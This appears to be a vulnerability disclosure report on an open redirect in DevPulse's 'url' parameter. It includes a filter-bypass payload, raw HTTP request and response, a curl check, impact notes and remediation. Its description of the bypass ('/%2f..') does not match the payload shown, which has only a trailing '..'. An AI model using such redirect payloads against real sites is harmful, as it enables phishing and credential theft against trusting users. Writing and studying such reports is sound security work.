## Title
Open Redirect - DevPulse

## Description
**Affected URL:** https://redirect.pwnedbox.site/

**Affected Parameter / Field:** `url` (GET query parameter)  

**Vulnerability Type:** Unvalidated Redirects and Forwards (Open Redirect)

An **Open Redirect** vulnerability exists in the `url` GET parameter on **DevPulse** (`https://redirect.pwnedbox.site/`). When a user clicks an outbound article link (such as **Read at postgresql.org →**), the application routes the request through `/?url=<DESTINATION_URL>` and issues an `HTTP 302 Found` redirect via the `Location` response header.

While the application implements basic validation to restrict arbitrary external domains, an attacker can bypass this filter by appending URL-encoded path traversal characters (`/%2f..`) to an external domain (e.g., `https://bing.com..`), causing the server to reflect the untrusted external domain in the `Location` header and redirect the victim off-site.

## Steps to Reproduce
1. Open a web browser and navigate to `https://redirect.pwnedbox.site/`.
2. Click any outbound article link (e.g., **Read at postgresql.org →**) and intercept the outgoing `GET /?url=...` request in Burp Suite.
3. Replace the `url` parameter value with the filter-bypass payload `https://bing.com..` (or navigate directly to `https://redirect[.]pwnedbox.site/?url=https://bing.com..`).
4. Observe that the server responds with `HTTP/2 302 Found` (`Location: https://bing.com..`) and automatically redirects the browser to `bing.com`.

## POC (Proof of Concept)
### Payload URL for https://redirect.pwnedbox.site/
```text
https://redirect[.]pwnedbox.site/?url=https://bing.com..
```

### HTTP Request
```http
GET /?url=https://bing.com.. HTTP/2
Host: redirect[.]pwnedbox.site
User-Agent: Mozilla/5.0
Accept: text/html,application/xhtml+xml
```

### HTTP Response
```http
HTTP/2 302 Found
Content-Type: text/html; charset=UTF-8
Location: https://bing.com..
```

### cURL Verification
```bash
curl -i "https://redirect[.]pwnedbox.site/?url=https://bing.com.."
```

## Impact
An attacker can craft a malicious link using the trusted `https://redirect[.]pwnedbox.site/` domain and trick users into clicking it to redirect them seamlessly to an attacker-controlled website. Successful exploitation allows an attacker to:
* Conduct highly convincing **phishing and credential-harvesting attacks** by leveraging user trust in the legitimate `redirect[.]pwnedbox.site` domain.
* Distribute malware or redirect victims to malicious landing pages.
* Potentially chain the open redirect with **OAuth token theft** or **SSRF** bypasses if trusted internal or third-party integrations rely on this redirect endpoint.

## Remediation
* **Use Strict Allowlist Validation:** Validate the `url` parameter against a strict server-side allowlist of approved domains and paths (e.g., `postgresql.org`, `developer.mozilla.org`, `blog.rust-lang.org`) after fully normalizing and decoding the URL.
* **Avoid User-Controlled Redirect Targets:** Instead of passing full URLs in the `url` parameter, map numeric article IDs (e.g., `/?article_id=1`) to hardcoded destination URLs stored on the backend.
* **Display an External Redirect Warning:** If dynamic external redirects are required, display an interstitial warning page notifying the user that they are leaving `redirect[.]pwnedbox.site` before forwarding them.
